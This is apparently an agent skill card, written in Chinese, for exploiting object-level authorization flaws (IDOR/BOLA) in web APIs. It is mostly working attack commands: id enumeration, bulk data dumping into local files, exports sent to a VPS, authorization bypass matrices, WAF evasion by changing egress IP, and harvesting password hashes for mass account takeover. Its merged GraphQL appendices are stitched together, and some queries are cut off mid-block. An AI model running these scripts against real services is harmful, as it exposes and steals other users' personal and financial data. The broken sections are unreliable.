---
name: idor-bola
aliases: ["改订单号能看别人订单吗", "两个号对比着测越权", "带id的接口都能越权吗"]
description: >-
  对象级越权（IDOR / BOLA）工序卡。触发：URL 路径或请求体里出现对象 id
  （/api/orders/12345、user_id=456、file_id=88、ids=[...]），或列表/导出接口一次收一组 id。
  产出：每个带 id 的端点一句结论 scoped / bola-read / bola-write / unknown，附双账号差分请求与导出量。
group: authz
chain_stage: ② 互联网资产权限·对象级
absorbed:
  - idor-bola-chain
  - api-object-scope-audit
  - api-authz-testing
  - api-authz-idor-testing
  - hunt-idor
  - offensive-idor
version: 1.0.0
---

# 对象级越权（IDOR / BOLA）

## 一、触发信号

- 路径里有递增数字或 UUID：`/api/orders/12345`、`/member/88/detail`、`/file/6f1c…`。
- body 或 query 里有 `id / uid / user_id / member_id / order_id / file_id / address_id`。
- 列表接口带 `ids=` 或导出接口一次收一组 id（这类最常直接信任客户端列表）。
- 前端 bundle 里能看到「详情 / 下载 / 预览 / 导出」类调用，但页面只渲染自己的数据。
- 手里有两个自己可控的账号（必须），或能自助注册第二个。

## 二、判据（先说清什么算拿到）

| 级别 | 门槛 | 记什么 |
|---|---|---|
| `bola-confirmed` | A 的票读 B 的对象，返回 B 的真实业务字段（手机尾号/邮箱/收货地址/金额/余额任一 ≥2 个），且与 B 自读 JSON 同名字段值一致；写越权另加：A 写后 **B 的票读回值已变**，且 A 自己的对象未变 | URL + 两个 id + 两个 token 的归属 + 差分的字段名 |
| `bola-unverified` | 200 且 body 非空，但字段全是公共数据（字典/城市/配置），无法归属到具体人 | 只进台账，不进报告 |
| `bola-hint` | 状态码或文案随 id 变化（404→200、`无权限`→`参数错误`、`total` 数变化），但没拿到他人内容 | 记变化前后的码/字节/文案 |
| `false-positive` | 三条负对照任一成立：**匿名也 200**、**随机 id 也 200 且字节完全相同**（参数被丢）、**A 与 B 返回字节相同**（自读自） | 记排除原因 |

硬门槛：**双账号是前提**。单账号最多判 `hint`；「A 的票读 A 的 id 得到 200」什么也不能证明。

## 三、命令

### 3.1 备好两侧（缺 B 就先注册，注册不了就停在这一步）

```bash
export T=<TARGET>                 # 例 https://api.example.com
export TA=<TOKEN_A>               # 我方账号 A
export TB=<TOKEN_B>               # 受害账号 B（必须自己可控）
export IDA=<ID_A>                 # A 自己的对象 id
export IDB=<ID_B>                 # B 的对象 id
export OBJ='/api/orders/{id}'     # 带 id 的路径模板，改成本次目标
curl -s -o /dev/null -w 'own+A=%{http_code} %{size_download}B\n' -H "Authorization: Bearer $TA" "$T${OBJ//\{id\}/$IDA}"
curl -s -o /dev/null -w 'foreign+B=%{http_code} %{size_download}B\n' -H "Authorization: Bearer $TB" "$T${OBJ//\{id\}/$IDB}"
```

### 3.2 四段 scope 证明（每个带 id 的端点都走完，脚本只依赖 stdlib）

```bash
python3 - <<'PY'
import os, json, urllib.request, urllib.error
T,TA,TB = os.environ['T'], os.environ['TA'], os.environ['TB']
IDA,IDB = os.environ['IDA'], os.environ['IDB']
OBJ = os.environ['OBJ']
def hit(tok, oid):
    req = urllib.request.Request(T + OBJ.format(id=oid))
    if tok: req.add_header('Authorization', 'Bearer ' + tok)
    try:
        r = urllib.request.urlopen(req, timeout=8); return r.status, r.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:
        return 0, ('ERR ' + str(e)[:60]).encode()
rows = [('own+A', hit(TA, IDA)), ('foreign+A', hit(TA, IDB)),
        ('foreign+B', hit(TB, IDB)), ('anon', hit(None, IDB)),
        ('rand+A', hit(TA, 98765432101))]
for n, (c, b) in rows:
    print(f'{n:10} {c} {len(b):>7}B {b[:90]!r}')
try:
    ja, jb = json.loads(rows[1][1]), json.loads(rows[2][1])
    if isinstance(ja, dict) and isinstance(jb, dict):
        same = [k for k in ja if k in jb and ja[k] == jb[k]]
        print('与B自读一致的字段数:', len(same), same[:10])
except Exception as e:
    print('非 JSON 响应，改看字节与关键字:', e)
PY
```

判读：`foreign+A` 有内容且与 `foreign+B` 一致 = 水平读成立；`rand+A` 也 200 且字节相同 = 参数没进查询（不是 IDOR，是自读）；`anon` 也 200 = 未授权访问，交 `unauth-exploit`。

### 3.3 批量替换（数字 id 邻域 + 并发 20，先看分布再看样本）

```bash
export T TA
mkdir -p dump
seq $((IDA-20)) $((IDA+200)) | grep -v "^$IDA$" | xargs -P 20 -I@ sh -c \
  'curl -s -o /dev/null -w "@ %{http_code} %{size_download}\n" \
   -H "Authorization: Bearer $TA" "$T/api/orders/@"' | awk '$2==200' | sort -k3 -nr | head -20
```

UUID/哈希 id 不可枚时，从导出、分享链接、邮件模板、日志页、上传回显里收 id 后再批打：

```bash
curl -s -H "Authorization: Bearer $TA" "$T/api/orders?page=1&size=200" | jq -r '.data[].id' > ids.txt
while read -r id; do
  printf '%s ' "$(curl -s -o /dev/null -w '%{http_code}' -H "Authorization: Bearer $TA" "$T${OBJ//\{id\}/$id}")"
  echo "$id"
done < ids.txt | sort | uniq -c | sort -rn | head
```

### 3.4 批量导出（一次收一组 id 的端点最脆，先探 size 上限再拉满）

```bash
for s in 20 50 100 500 1000; do
  echo "size=$s -> $(curl -s -H "Authorization: Bearer $TA" "$T/api/orders?page=1&size=$s" | jq '.data|length')"
done
for p in $(seq 1 40); do
  curl -s -H "Authorization: Bearer $TA" "$T/api/orders?page=$p&size=500" -o "dump/orders-$p.json"
done
jq -s 'map(.data // []) | add | length' dump/orders-*.json
# 导出端点往往不看归属：直接喂一组他人的 id
curl -s -H "Authorization: Bearer $TA" "$T/api/orders/export?ids=$IDB,${IDB%?}1" -o dump/foreign.csv; wc -l dump/foreign.csv
```

导出的物料落到 `<VPS>` 的 `~/case/<target>/` 再统计，别在目标会话里反复拉；对象里有 `url/webhook/callback` 字段时用 `<COLLAB>` 起回调，确认服务端真去取了（转 `oob-verify`）。

### 3.5 写路径（只写自己造的标记对象，或写 B 后立刻读回对差）

```bash
curl -s -X PATCH -H "Authorization: Bearer $TA" -H 'Content-Type: application/json' \
  -d '{"id":'"$IDB"',"nickname":"tgs-<RAND>"}' "$T/api/profile/edit"; echo
curl -s -H "Authorization: Bearer $TB" "$T/api/profile" | head -c 300   # 值变了才是真写
```

### 补充：api-authz-idor-testing 的可执行细节

**先按报错格式给鉴权中间件定族（一票定性）**：同一族中间件对「参数错 / 无权限 / 未登录」回完全相同的错误码与包装结构。先发三个畸形请求（缺必需头、签名算错、空 body），三者回同一个壳 ⇒ 该族会把人参差异整体盖掉，后面的逐字节差分全部作废，只能记 `hint`。

```bash
# 三值差分：A 的票打 own / foreign / 随机 id；三者 md5 相同 = 参数没进查询（自读，不是 IDOR）
for oid in "$IDA" "$IDB" 98765432101; do
  printf '%-14s ' "$oid"
  curl -s -o /tmp/o.$$ -w '%{http_code} %{size_download} ' -H "Authorization: Bearer $TA" "$T${OBJ//\{id\}/$oid}"
  md5sum /tmp/o.$$ | cut -c1-8
done
# 结论必须连"请求配方版本"一起记：改过头/签名/信封层之后，旧差分结论降级为待复证
```

**路径级绕过：`403` 不等于接口不可达**。`/api/x/` 目录 403 但 `/api/x`、`/api/x/index`、`/api/x%2f`、`/API/X`、`/api/x/./` 各自单独看码；老框架（TP/Laravel）常有「目录拒 + 入口放」的组合。

**表级接口全封时不要收手写「拿不到用户表」，改成枚举命中信号**：

```bash
for m in GET POST PUT PATCH DELETE OPTIONS; do
  printf '%-8s ' "$m"; curl -s -o /dev/null -w '%{http_code}\n' -X $m -H "Authorization: Bearer $TA" "$T/api/admin/users"
done
```

- 命中（端点存在、只是方法不匹配 ⇒ 鉴权与请求方法无关，同族对该方法同样漏挂，补测缺字段 body）：`405` + `Allow:`、`422`/参数校验错误、业务错误码。
- 判负：`401`/`403`/`302→login`，但**端点存在要记进清单**（下一轮换路径还能到它）。
- 枚举结论**按模块分组**：测到几条 401 不能推断整族已鉴权，也不能因整族 401 把该族划掉。

**属性级越权（API3）：列表接口回吐凭证字段 → 批量 ATO**

```bash
curl -s "$T/api/orders?page=1&size=100" -H "Authorization: Bearer $TA" | jq -c 'map(keys)|add|unique'
```

- 盯 `password_md5`/`password`/`salt`/`hash`（无盐弱哈希，top-100 字典本地撞，零成本别跳过）、`withdrawPassword`/`payPassword`/`fundPwd`（配无旧密覆盖接口 = 提款密改绑）。
- 同一响应里新旧两套字段并存（bcrypt 现行 + 历史 `password_md5`）= 通配返回，**一律拉全集**，别只看前端展示字段。
- 平铺 `creator_id`/`creator_name`/`creator_avatar` 常 100% 填充可做归属判定；但非空计数可能是布尔标志（`display_contact_info` 值是 `1` 不是联系方式）⇒ **统计前先打印样本值**。

**uid 镜像钥匙（多租户共用 JWT 密钥 + 各租户从 1 编号，全只读三步）**

```bash
curl -s "https://<tenant>/v1/register" -d '{"phone":"<FRESH>","code":"<OCR>"}' -H 'Content-Type: application/json'   # → {"token":"…","uid":626}
curl -s "https://<main>/v1/user" -H "Authorization: Bearer <TENANT_TOKEN>"                                            # → 主站 uid 626 的真实档案
curl -s "https://<main2>/v1/user" -H "Authorization: Bearer <TENANT_TOKEN>"                                           # 换第二个租户排除"主站同库"
```

### 补充：hunt-idor 的可执行细节

**端点形态清单**（比 `/api/users/{id}` 更容易漏的多租户与文件面）：`/api/v*/orders/{order_id}`、`/invoices/download?id=`、`/reports/{uuid}/`、`/messages/{thread_id}`、`/admin/orgs/{org_id}/members`、`/migration/{migration_id}/files`、`/api/business/{business_id}/`、`/vouchers/{voucher_id}/policy`。

```bash
# 从 bundle 挖 id 与调用模板
curl -s https://<TARGET>/static/app.js | grep -Eo '"id":"[a-f0-9-]{36}"' | sort -u
curl -s -H "Cookie: session=$TA" https://<TARGET>/api/v1/dashboard | python3 -m json.tool | grep -i "_id"
# 源码侧差异法：无 user 作用域的直接查询就是 BOLA 候选
grep -r "findById\|findOne\|getById" --include="*.js" .
grep -r "Model\.find(params" --include="*.js" .      # 对照安全写法 Model.find({_id: params.id, userId: req.user.id})
# 未文档化方法补齐
for m in GET POST PUT PATCH DELETE OPTIONS HEAD; do echo "== $m"; curl -s -o /dev/null -w '%{http_code}\n' -X $m -H "Authorization: Bearer $TB" "https://<TARGET>/api/v1/users/$IDA/profile"; done
```

**GraphQL Relay 全局 id 是最高产的 BOLA 面**：`node(id:"gid://shop/<Type>/<n>")` 只校验顶层，嵌套关系不再按归属复验：

```bash
curl -s -X POST https://<TARGET>/graphql -H "Authorization: Bearer $TB" -H 'Content-Type: application/json' \
  -d '{"query":"{ node(id:\"gid://shop/Customer/123\") { ... on Customer { email orders { totalPrice paymentMethods { cardLast4 } } } } }"}'
```

**六条高分链（单点只值 Low-Medium，链起来才是 Critical）**：① `/users/{id}/email` 改邮箱 + 缺重认证 → 找回密码 → ATO；② 文件下载 IDOR + `Content-Disposition: filename=` 未过滤（塞 `"; <script>…`）→ 下载反射 XSS → 会话窃取；③ GraphQL `node(id:)` GID 遍历跨租户批量拉数据；④ `/teams/{id}/members` POST 加成员 + body 批量赋值 → 拿下受害团队角色；⑤ 软删除后 token 仍有效 → 持久跨租户访问；⑥ 双 IDOR（`/users/{id}/orders` → `/orders/{id}/refund`）打到受害商户资金面。

**判据补充**：成功 = 200 且回的是 B 的**真实业务字段**，空数组 / 字段被打码 / 200 里写 `access denied` 都算 N/A（这是 bug bounty 上最大的一类误报）。UUID 型 id 只有拿到泄漏出处（导出、邮件、分享链接、日志页）才成立，报告里要写明泄漏源。

### 补充：offensive-idor 的可执行细节

**编码/混淆 id 直接按同一套编码递增**：

```bash
# base64 型：/api/document/MjQ2 (="246") → 递增后重新编码
for n in 246 247 248; do printf '%s -> ' "$n"; printf '%s' "$n" | base64; done
# 哈希/UUID 不可枚时，先收 id（导出、列表、分享链接、上传回显）再批打
```

**绕过矩阵（按顺序打完再判死）**

```bash
# ① 换方法：GET 挡、POST/PUT 通
curl -s -o /dev/null -w '%{http_code}\n' -X POST "https://<TARGET>/api/users/$IDB" -H "Authorization: Bearer $TA"
# ② 换 Content-Type：json 挡、xml/form 通（解析器不同 → 校验分支不同）
curl -s -X PUT "https://<TARGET>/api/users/$IDB" -H 'Content-Type: application/xml' -H "Authorization: Bearer $TA" -d "<user><id>$IDB</id></user>"
# ③ HTTP 参数污染：谁先谁后决定后端取哪个
curl -s "https://<TARGET>/api/document?id=$IDA&id=$IDB" -H "Authorization: Bearer $TA"
curl -s "https://<TARGET>/api/document?user_id=$IDA&user_id=$IDB" -H "Authorization: Bearer $TA"
curl -s "https://<TARGET>/api/users?user_id[]=$IDA&user_id[]=$IDB" -H "Authorization: Bearer $TA"
# ④ 大小写/点段/%2F 绕过路由层正则
curl -s -o /dev/null -w '%{http_code}\n' "https://<TARGET>/API/users/$IDB" -H "Authorization: Bearer $TA"
curl -s -o /dev/null -w '%{http_code}\n' -X POST "https://<TARGET>/users/delete/$IDA/../$IDB" -H "Authorization: Bearer $TA"
# ⑤ 版本降级：新版本修了、旧版本还在
curl -s -o /dev/null -w 'v3=%{http_code} ' "https://<TARGET>/v3/users/$IDB" -H "Authorization: Bearer $TA"
curl -s -o /dev/null -w 'v1=%{http_code}\n' "https://<TARGET>/v1/users/$IDB" -H "Authorization: Bearer $TA"
```

**字段名 casing 矩阵（批量赋值/越权的实战命中率高于换 id）**：同一语义字段挨个试 `userId` / `user_id` / `UserId` / `USER_ID`；嵌套体里同时塞 `owner_id`（自己）与 `target_id`（受害），看后端认哪个。JWT 里的 `sub`、`org_id` 与签名 cookie 也要试篡改——服务端常只验签不按主体重新鉴权。

**策略即代码（OPA / Cedar）直接 fuzz 策略输入**：

```bash
curl -s -X POST "https://<TARGET>/v1/data/authz/allow" -H 'Content-Type: application/json' \
  -d '{"input":{"user":{"id":"'$IDA'","role":"user"},"resource":{"id":"'$IDB'","owner_id":"'$IDB'"}}}'
```

`allow: true` 且未带 `owner == input.user.id` 断言 = 策略缺 owner 检查，比单个端点 BOLA 值钱得多（一次命中覆盖整族）。

### 补充：hunt-fintech-graphql 的可执行细节

> 源卡 `hermes-skills/security/hunt-fintech-graphql/SKILL.md`（14071 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Payload & Detection Patterns**

```graphql
mutation {
  transferFunds(input: {
    idempotencyKey: "test-key-001"
    sourceAccountId: "acc_1"
    destAccountId: "acc_2"
    amount: "10.00"
  }) { transactionId status }
}
```

**Attack Surface Signals**

```bash
/graphql/ledger
/graphql/payments
/api/wallet/graphql
/internal/ledger-graphql
/banking/graphql
```

### 补充：hunt-graphql 的可执行细节

> 源卡 `hermes-skills/security/hunt-graphql/SKILL.md`（21357 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**Payload & Detection Patterns**

```graphql
{
  __schema {
    types {
      name
      fields {
        name
        type {
          name
          kind
        }
      }
    }
```

**Attack Surface Signals**

```bash
/graphql
/api/graphql
/v1/graphql
/query
/gql
/graph
/api/v2/graphql
/internal/graphql
```

**Verification**

```bash
   grep -q "name: hunt-graphql" SKILL.md && echo "PASS: skill frontmatter present" || echo "FAIL"
   grep -q "revision_date:" SKILL.md && echo "PASS: revision date present" || echo "FAIL"
```

### 补充：offensive-graphql 的可执行细节

> 源卡 `hermes-skills/security/offensive-graphql/SKILL.md`（21864 B）已并入本卡；以下是从该卡命令面提炼的可执行细节。

**1 -- Endpoint Discovery and Fingerprinting**

```bash
curl -s -X POST https://target.com/graphql \
  -H "Content-Type: application/json" \
  -d '{"query":"{__typename}"}' | jq .
```

**Engagement Cheatsheet**

```text
RECON
  Endpoint discovery       curl POST /graphql, /v1/graphql, /api/graphql with {__typename}
  Fingerprint              graphw00f -t <url>
  Introspection dump       Full __schema query via Altair or InQL
  Config audit             graphql-cop -t <url>
  Visualize schema         Introspection JSON into GraphQL Voyager

BLIND SCHEMA RECOVERY
  Field suggestions        Query invalid fields, collect "Did you mean" responses
  Automated recovery       clairvoyance -t <url> -w wordlist.txt
  Client bundles           grep -oP '(query|mutation|fragment)\s+\w+' main.js
  Apollo sandbox           Navigate to endpoint in browser

AUTH TESTING
```

**2 -- Introspection and Blind Schema Reconstruction**

```graphql
query FullIntrospection {
  __schema {
    queryType { name }
    mutationType { name }
    subscriptionType { name }
    types {
      kind name description
      fields(includeDeprecated: true) {
        name args { name type { ...T } defaultValue } type { ...T }
      }
      inputFields { name type { ...T } defaultValue }
      interfaces { ...T }
```

## 四、升级路径

| 拿到什么 | 下一步 | 交给哪张卡 |
|---|---|---|
| `foreign+A` 读到他人资料/订单 | 换写路径 + 找导出/批量端点放大 | `api-bulk-dump` / `admin-console-postauth` |
| 参数 `tenant_id/shop_id` 可覆盖 | 跨租户面 | `tenant-isolation` |
| 低权票能打管理端点 | 功能级越权 | `bfla-vertical` |
| 能改 `role/is_admin/status` | 字段回灌提权 | `mass-assignment-role` |
| 导出拿到 ≥1 万条结构化数据 | 计数、去重、抽样落证 | `data-exfil-verify` / `score-coverage` |
| 全是 404/403 且随机 id 也 404 | 该面关闭，转端点发现 | `api-contract-mining` |

## 五、常见假阴性

1. **只用一个账号判「无 IDOR」**：自己读自己永远 200，必须双账号。
2. **200 但 `data:[]` 就判安全**：`user_id/tenant_id` 可能被静默忽略，改参数看 `total` 是否变化；`total` 不动 = 参数是摆设。
3. **参数名猜错**：`id / xxx_id / xxxId / key / aid` 逐个试，看错误文案是否从「请选择」变成「记录不存在」——文案出现记录级分支才是真参数名，参数名错时所有越权测试都是无效请求。
4. **写越权被「假写」骗过**：服务端吞掉 body 里的 id、只改会话主体，回 200 但对方数据没变。写前写后各读 self 与 foreign 两边才能定性。
5. **探测会话里重新登录**：再次登录会轮换 token，之后全部回「请登录」，极易误判为「该模块有独立鉴权」。怀疑 token 时先用已知可用端点在同一会话复验。
6. **本租户 0 对象就放弃**：自己的列表为空反而最好——导出/授权端点仍接受任意 id，不必先造数据。

## 六、清理与留痕

- 自建对象与标记昵称（`tgs-<RAND>`）测完全删；写越权的对方字段改回原值并读回确认。
- 导出文件只留 `evidence/` 下的最小样本，全量落 `<VPS>`，不写进本机库；报告只写条数与字段名，不贴明文 PII。
- 并发压到 20 以内、单端点间隔 ≥100ms，命中 WAF 429 就停一轮并换出口。
- 落库写清：目标 URL、两个 id 的归属、两个 token 的账号、差分字段名、可粘贴的原始请求。
- 只读他人 + 只写自己的标记对象；删除类请求一次都不发。

## 七、与相邻卡分工

- `bfla-vertical`：换「功能」不换「对象」（低权票打管理面）——垂直越权不在本卡。
- `tenant-isolation`：换租户标识（header/子域/body claim）的隔离测试。
- `mass-assignment-role`：body 多塞特权字段，不是换 id。
- `api-contract-mining`：本卡的前提——端点清单从 bundle / OpenAPI / 菜单树里先拿全。
- `admin-console-postauth`：进后台之后按六件事收割，本卡不碰后台。
